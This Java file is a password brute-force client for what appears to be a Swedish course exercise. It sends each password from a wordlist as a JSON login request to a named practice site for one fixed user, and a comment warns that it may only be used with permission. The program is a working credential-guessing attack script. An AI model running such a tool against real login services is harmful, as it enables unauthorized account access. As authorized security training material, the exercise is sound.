package se.apiva;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URI;
import java.nio.charset.StandardCharsets;

/**
 * Enkel brute force-klient för övningen "Knäcka lösenord".
 * Testar lösenorden i passwords.txt ett i taget mot kursens HackMeSite.
 *
 * Använd bara mot system du har tillstånd att testa - annars är det dataintrång (BrB 4 kap. 9 c §).
 */
public class App 
{
    private static final String TARGET_URL = "https://hackme.apiva.se/login";
    private static final String USERNAME = "anders.persson";
    private static final int DELAY_MS = 100;

    public static void main( String[] args )
    {
        // Read passwords (line by line) from an external file
        String passwordFile = "passwords.txt";
        InputStream inputStream = App.class
                .getClassLoader()
                .getResourceAsStream(passwordFile);

        if (inputStream == null) {
            System.err.println("Hittar inte " + passwordFile + " - lägg filen i src/main/resources.");
            return;
        }

        try (BufferedReader br = new BufferedReader(new InputStreamReader(inputStream, StandardCharsets.UTF_8))) {
            String password;
            while ((password = br.readLine()) != null) {
                sendLoginRequest(USERNAME, password.trim()); // Send a login request
                Thread.sleep(DELAY_MS); // Wait a short while before next try - do not remove!
            }
        } catch (IOException | InterruptedException e) {
            e.printStackTrace();
        }
    }

    /**
     * Sends a login request
     * @param username The username to log in with
     * @param password The password to try
     */
    private static void sendLoginRequest(String username, String password) {
        try {
            // Create a connection for the target service
            HttpURLConnection connection = (HttpURLConnection) URI.create(TARGET_URL).toURL().openConnection();
            connection.setRequestMethod("POST");
            connection.setRequestProperty("Content-Type", "application/json");
            connection.setDoOutput(true);

            // Create the POST data
            String postData = """
                    {
                        "username": "USERNAME",
                        "password": "PASSWORD"
                     }
                    """;
            // Escapa så att lösenord med " eller \ inte ger trasig JSON (JSON-injektion)
            postData = postData.replace("USERNAME", escapeJson(username));
            postData = postData.replace("PASSWORD", escapeJson(password));

            // Send the request
            try (OutputStream os = connection.getOutputStream()) {
                os.write(postData.getBytes(StandardCharsets.UTF_8));
            }

            // Read the response
            int responseCode = connection.getResponseCode();
            String responseMessage = "FAILURE";
            if (responseCode == HttpURLConnection.HTTP_OK) {
                responseMessage = readResponse(connection);
            }

            // Show the result
            System.out.println("[" + responseCode + "] Password: " + password + " -> " + responseMessage);

            connection.disconnect();
        } catch (IOException e) {
            System.err.println("Not so good: " + e.getMessage());
        }
    }

    /**
     * Reads the response from the server from a HttpURLConnection instance.
     * @param connection The connection instance
     * @return A string with the received response
     * @throws IOException if the response could not be read
     */
    private static String readResponse(HttpURLConnection connection) throws IOException {
        try (BufferedReader br = new BufferedReader(new InputStreamReader(connection.getInputStream(), StandardCharsets.UTF_8))) {
            StringBuilder response = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) {
                response.append(line);
            }
            return response.toString();
        }
    }

    /**
     * Escapar tecken som har särskild betydelse i en JSON-sträng.
     * @param value Värdet som ska in i JSON
     * @return Ett värde som är säkert att lägga mellan citattecken i JSON
     */
    private static String escapeJson(String value) {
        StringBuilder sb = new StringBuilder();
        for (char c : value.toCharArray()) {
            switch (c) {
                case '"' -> sb.append("\\\"");
                case '\\' -> sb.append("\\\\");
                case '\n' -> sb.append("\\n");
                case '\r' -> sb.append("\\r");
                case '\t' -> sb.append("\\t");
                default -> {
                    if (c < 0x20) {
                        sb.append(String.format("\\u%04x", (int) c));
                    } else {
                        sb.append(c);
                    }
                }
            }
        }
        return sb.toString();
    }
}
